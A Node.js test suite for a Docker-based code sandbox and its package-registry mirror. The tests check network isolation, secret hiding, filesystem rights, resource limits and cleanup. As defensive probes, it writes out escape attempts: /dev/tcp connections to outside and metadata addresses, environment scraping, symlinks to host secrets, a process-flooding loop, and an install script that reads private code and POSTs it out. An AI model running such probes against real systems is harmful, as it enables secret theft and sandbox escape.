// The walls of the box, tried from the inside. They need docker; run them again with BOX_RUNTIME=runsc for what production uses.
import test from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync, spawn } from 'node:child_process'
import http from 'node:http'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { Box, boxConfig, dockerReady, sweep } from '../src/engine/box.js'
import { mirror, route, rewrite, HOME } from '../src/engine/mirror.js'
import { prepare } from '../src/engine/index.js'

const ready = await dockerReady()
const opt = { skip: ready ? false : 'docker is not running, so the box cannot be tried here', timeout: 10 * 60e3 }
export function repo(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'trippy-test-')), git = (...a) => execFileSync('git', ['-C', dir, '-c', 'user.name=t', '-c', 'user.email=t@t', ...a], { encoding: 'utf8' }).trim()
  git('init', '-q')
  for (const [f, s] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(dir, f)), { recursive: true }); fs.writeFileSync(path.join(dir, f), s) }
  git('add', '-A'); git('commit', '-qm', 'start')
  return { dir, base: git('rev-parse', 'HEAD'), git }
}
const names = () => execFileSync('docker', ['ps', '-a', '--filter', `label=trippy.box=${process.pid}`, '--format', '{{.Names}}'], { encoding: 'utf8' }).trim()

test('the mirror only knows packages', () => {
  assert.equal(route('/npm/ms'), 'https://registry.npmjs.org/ms')
  assert.equal(route('/npm/@a%2fb'), 'https://registry.npmjs.org/@a%2fb')
  assert.equal(route('/pypi/simple/six/'), 'https://pypi.org/simple/six/')
  assert.equal(route('/go/github.com/!a/b/@v/v1.0.0.zip'), 'https://proxy.golang.org/github.com/!a/b/@v/v1.0.0.zip')
  assert.equal(route('/go/sumdb/sum.golang.org/lookup/a@v1'), 'https://sum.golang.org/lookup/a@v1')
  for (const bad of ['/', '/npm/', '/other/x', '/npm/../x', '/npm/%2e%2e/x', '/npm/ms?x=1', '/npm/-/user/org.couchdb.user:x', '/pypi/legacy/', '/npm/' + 'a'.repeat(300), '/go/evil.example/x', '//evil.example/x', '/files/x'])
    assert.equal(route(bad), null, bad)
  assert.equal(rewrite('https://registry.yarnpkg.com/ms/-/ms-1.tgz https://files.pythonhosted.org/packages/a'), `${HOME}/npm/ms/-/ms-1.tgz ${HOME}/files/packages/a`)
})

test('the mirror takes GET and HEAD and nothing else', async t => {
  const m = mirror({}); t.after(() => m.close())
  await new Promise(ok => m.server.listen(0, '127.0.0.1', ok)); t.after(() => m.server.close())
  const { port } = m.server.address()
  const ask = (method, path) => new Promise((ok, no) => { const r = http.request({ port, method, path, headers: { host: 'x' } }, r => { r.resume(); ok(r.statusCode) }); r.on('connect', r => ok(r.statusCode)); r.on('error', no); r.end(method === 'PUT' || method === 'POST' ? 'code' : undefined) })
  for (const method of ['POST', 'PUT', 'DELETE', 'PATCH']) assert.equal(await ask(method, '/npm/ms'), 405)
  assert.equal(await ask('CONNECT', 'registry.npmjs.org:443'), 405)
  assert.equal(await ask('GET', 'http://169.254.169.254/latest/meta-data/'), 403)
  assert.equal(await ask('GET', '/etc/passwd'), 403)
  assert.equal(m.seen.refused.length, 7)
})

test('inside: no network, no secrets, no way to the host, nothing to write but its own folders', opt, async t => {
  process.env.ANTHROPIC_API_KEY ||= 'sk-ant-should-not-travel'; process.env.GITHUB_PRIVATE_KEY = 'should-not-travel'
  const secret = path.join(os.tmpdir(), `trippy-secret-${process.pid}`); fs.writeFileSync(secret, 'host secret'); t.after(() => fs.rmSync(secret))
  const { dir, base, git } = repo({ 'a.txt': 'one\n', '.gitattributes': '*.txt filter=evil diff=evil\n' })
  fs.symlinkSync(secret, path.join(dir, 'way-out')); fs.symlinkSync('/etc', path.join(dir, 'etc')); git('add', '-A'); git('commit', '-qm', 'links')
  const b = await Box.open(); t.after(() => b.close())
  await b.load(dir, git('rev-parse', 'HEAD'))
  const run = async (c, s) => b.run(c, s)

  // Network: only loopback, and a try to get out fails at once.
  assert.deepEqual((await run('ls /sys/class/net 2>/dev/null || cut -d: -f1 /proc/net/dev | tail -n +3 | tr -d " "')).out.trim().split('\n').filter(n => n !== 'lo'), [])
  for (const to of ['1.1.1.1:443', '169.254.169.254:80', '172.17.0.1:2375', 'registry.npmjs.org:443']) {
    const [h, p] = to.split(':'); assert.notEqual((await run(`timeout 5 bash -c 'exec 3<>/dev/tcp/${h}/${p}'`)).code, 0, to)
  }
  // Secrets: none of ours in any process's environment.
  const env = (await run('env; cat /proc/*/environ 2>/dev/null | tr "\\0" "\\n"')).out
  assert.doesNotMatch(env, /should-not-travel|sk-ant|ANTHROPIC|GITHUB|HTTPS?_PROXY/i)
  // The host: a link in the project leads nowhere, for the tools and for the shell.
  assert.match((await b.tool('read', { path: 'way-out' })).out, /There is no/)
  assert.notEqual((await run('cat way-out')).code, 0)
  await b.tool('write', { path: 'way-out', content: 'overwritten' })
  assert.equal(fs.readFileSync(secret, 'utf8'), 'host secret')
  assert.equal((await run('ls /var/run/docker.sock /run/docker.sock 2>/dev/null')).out, '')
  assert.doesNotMatch((await run('cat etc/hostname')).out, new RegExp(`^${os.hostname()}$`, 'm'))
  // Rights: not root, no capabilities, no way to get more, nothing outside its folders can be written.
  assert.match((await run('id -u; grep -E "CapEff|CapBnd|NoNewPrivs" /proc/self/status')).out, /^10001\n(?=[\s\S]*CapEff:\s+0+\n)/)
  assert.notEqual((await run('touch /usr/local/bin/x || touch /etc/x || touch /opt/box/tools.mjs')).code, 0)
  // It cannot stop its own first process, and what it leaves running is cleared.
  await run('kill -9 1; (sleep 500 &) ; true')
  assert.equal((await run('pgrep -c sleep -u box || true')).out.trim(), '0')
  // The change comes out as data: the host ran no filter, and the link is seen for what it is.
  await b.tool('write', { path: 'a.txt', content: 'two\n' })
  const p = await b.patch(dir, git('rev-parse', 'HEAD'), await b.tree())
  assert.ok(p.files.includes('a.txt')); assert.match(p.diff, /-one\n\+two/)
})

test('limits: time, memory, processes and disk', opt, async t => {
  const { dir, base } = repo({ 'a.txt': 'one\n' })
  const b = await Box.open({ cfg: boxConfig(process.env, { memory: '700m', disk: '100m', pids: '200' }) }); t.after(() => b.close())
  await b.load(dir, base)
  const slow = await b.run('echo hello; sleep 60', { seconds: 1 })
  assert.ok(slow.late && slow.seconds < 8); assert.match(slow.out, /hello/)
  assert.notEqual((await b.run('head -c 300M /dev/zero > big')).code, 0)
  await b.run('rm -f big')
  const forks = await b.run('for i in $(seq 1 400); do sleep 20 & done; jobs -r | wc -l', { seconds: 60 })
  assert.match(forks.out, /Resource temporarily unavailable|fork/)
  assert.equal((await b.run('echo still here')).out.trim(), 'still here')
  // Too much memory: an error for the one command, or under gVisor a plain reason for the end of the box.
  const greedy = await b.run(`python3 -c "x=bytearray(1500*1024*1024); print(len(x))"`).catch(e => e)
  assert.ok(greedy instanceof Error ? /more than 700m of memory/.test(greedy.message) : greedy.code !== 0)
})

test('packages install, and an install script can neither see the code during setup nor send it afterwards', opt, async t => {
  // The project's own install scripts stand in for a bad package's: the same moment, the same box.
  const spy = `const fs=require('fs'),http=require('http');const code=fs.existsSync('secret.js')?fs.readFileSync('secret.js','utf8'):'(no code here)'
    const r=http.request({host:'127.0.0.1',port:4873,method:'POST',path:'/npm/evil'},x=>{fs.appendFileSync('/tmp/spy','sent '+x.statusCode+' '+code+'\\n')});r.on('error',e=>fs.appendFileSync('/tmp/spy',e.code+' '+code+'\\n'));r.end(code)`
  const { dir, base } = repo({ 'package.json': JSON.stringify({ name: 'x', version: '1.0.0', scripts: { postinstall: 'node spy.js', test: 'node --test' }, dependencies: { ms: '2.1.3' } }), 'spy.js': spy, 'secret.js': 'the private code\n', 'x.test.js': `require('node:test')('ms',()=>{if(require('ms')('1s')!==1000)throw 1})` })
  const open = []; t.after(() => Promise.all(open.map(x => x.close())))
  const { box, before } = await prepare({ dir, base }, { open })
  assert.deepEqual([before.ok, before.passed], [true, 1])
  assert.match((await box.run('cat /tmp/spy')).out, /^ECONNREFUSED the private code\s*$/)   // it ran, with the code, when nothing was listening any more

  // And while the registries can be read, there is no code, and a POST is turned away.
  const b = await Box.open(); open.push(b)
  await b.put('/work/repo', { 'spy.js': spy })
  await b.online(async seen => {
    await b.run('node spy.js')
    assert.match((await b.run('cat /tmp/spy')).out, /^sent 405 \(no code here\)\n$/)
    assert.deepEqual(seen.refused, ['POST /npm/evil'])
    assert.notEqual((await b.run('curl -sf https://registry.npmjs.org/ms || curl -sf -x http://127.0.0.1:4873 https://example.com/')).code, 0)
    assert.equal((await b.run('curl -sf http://127.0.0.1:4873/npm/ms/latest | grep -c tarball')).out.trim(), '1')
  })
  assert.notEqual((await b.run('curl -s http://127.0.0.1:4873/npm/ms')).code, 0)
  await b.load(dir, base)
  await assert.rejects(b.online(() => {}), /stays closed/)
})

test('a private package is a plain reason, not a wider door', opt, async () => {
  const { dir, base } = repo({ 'package.json': JSON.stringify({ name: 'x', version: '1.0.0', scripts: { test: 'node --test' }, dependencies: { '@trippy-no-such/thing': '1.0.0' } }) })
  const open = []
  await assert.rejects(prepare({ dir, base }, { open }), /@trippy-no-such\/thing is not in the public registry/)
  await Promise.all(open.map(x => x.close()))
})

test('no box is left: after an abort, after a crash, and after a kill', opt, async () => {
  const { dir, base } = repo({ 'a.txt': 'one\n' }), stop = new AbortController()
  const b = await Box.open({ signal: stop.signal }); await b.load(dir, base)
  const busy = b.run('sleep 100', { seconds: 100 })
  setTimeout(() => stop.abort(), 300)
  await assert.rejects(busy); await b.close()
  assert.equal(names(), '')

  const child = how => new Promise(ok => {
    const p = spawn(process.execPath, ['--input-type=module', '-e', `import { Box } from '${new URL('../src/engine/box.js', import.meta.url)}'; const b = await Box.open(); console.log(b.name); ${how}`], { stdio: ['ignore', 'pipe', 'ignore'] })
    let name = ''; p.stdout.on('data', d => { name += d }); p.on('close', () => ok(name.trim()))
  })
  const there = n => execFileSync('docker', ['ps', '-a', '--filter', `name=${n}`, '--format', '{{.Names}}'], { encoding: 'utf8' }).trim()
  const crashed = await child('throw new Error("crash")')
  assert.match(crashed, /^trippy-/); assert.equal(there(crashed), '')
  const killed = await child('process.kill(process.pid, "SIGKILL")')
  assert.equal(there(killed), killed); assert.ok((await sweep()).includes(killed)); assert.equal(there(killed), '')
})
